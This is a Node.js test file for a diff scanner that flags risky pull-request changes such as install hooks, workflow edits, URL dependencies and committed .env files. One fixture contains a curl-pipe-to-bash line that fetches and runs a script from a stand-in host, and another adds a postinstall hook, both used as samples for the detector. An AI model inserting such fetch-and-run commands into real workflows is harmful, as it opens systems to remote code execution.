'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { findRiskyChanges } = require('../lib/risky');

function file(overrides = {}) {
  return {
    filename: 'src/app.js',
    status: 'modified',
    additions: 1,
    deletions: 0,
    patch: '@@ -1,1 +1,2 @@\n const a = 1;\n+const b = 2;',
    ...overrides,
  };
}

function titles(findings) {
  return findings.map((f) => f.title).join('\n');
}

test('package.json lifecycle script gives BLOCK', () => {
  const findings = findRiskyChanges([
    file({
      filename: 'package.json',
      patch: '@@ -5,2 +5,3 @@\n "scripts": {\n+  "postinstall": "node setup.js",\n   "test": "node --test",',
    }),
  ]);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].severity, 'BLOCK');
  assert.ok(titles(findings).includes('runs automatically'));
});

test('workflow curl | bash gives BLOCK, a plain workflow edit gives REVIEW', () => {
  const blocked = findRiskyChanges([
    file({
      filename: '.github/workflows/ci.yml',
      patch: '@@ -1,1 +1,2 @@\n name: ci\n+  run: curl -sSL https://x.example/i.sh | bash',
    }),
  ]);
  assert.equal(blocked[0].severity, 'BLOCK');

  const plain = findRiskyChanges([
    file({
      filename: '.github/workflows/ci.yml',
      patch: '@@ -1,1 +1,2 @@\n name: ci\n+  timeout-minutes: 10',
    }),
  ]);
  assert.equal(plain[0].severity, 'REVIEW');
  assert.ok(titles(plain).includes('Workflow file changed'));
});

test('URL dependency, committed .env file and a file with no patch give REVIEW', () => {
  const findings = findRiskyChanges([
    file({
      filename: 'package.json',
      patch: '@@ -8,1 +8,2 @@\n "dependencies": {\n+  "left-pad": "git+https://github.com/a/b.git",',
    }),
    file({ filename: '.env', patch: '@@ -0,0 +1,1 @@\n+A=1' }),
    file({ filename: 'assets/logo.png', patch: undefined, additions: 0, deletions: 0 }),
  ]);
  const text = titles(findings);
  assert.ok(text.includes('Dependency added from a URL'));
  assert.ok(text.includes('Environment file committed'));
  assert.ok(text.includes('Not scanned'));
  assert.equal(findings.every((f) => f.severity === 'REVIEW'), true);
});

test('deletions, file count and removed-line ratio give REVIEW', () => {
  const many = Array.from({ length: 501 }, (_, i) => file({ filename: 'src/f' + i + '.js' }));
  const countText = titles(findRiskyChanges(many));
  assert.ok(countText.includes('501 files (limit 500)'));

  const removed = titles(
    findRiskyChanges([file({ filename: 'src/gone.js', status: 'removed', additions: 0, deletions: 10 })])
  );
  assert.ok(removed.includes('Deleted file: src/gone.js'));

  const ratio = titles(
    findRiskyChanges([file({ filename: 'src/a.js', additions: 1, deletions: 9 })])
  );
  assert.ok(ratio.includes('90% of changed lines removed'));
});

test('max_files from config replaces the default limit', () => {
  const files = [file(), file({ filename: 'src/b.js' })];
  const findings = findRiskyChanges(files, { maxFiles: 1 });
  assert.ok(titles(findings).includes('2 files (limit 1)'));
});
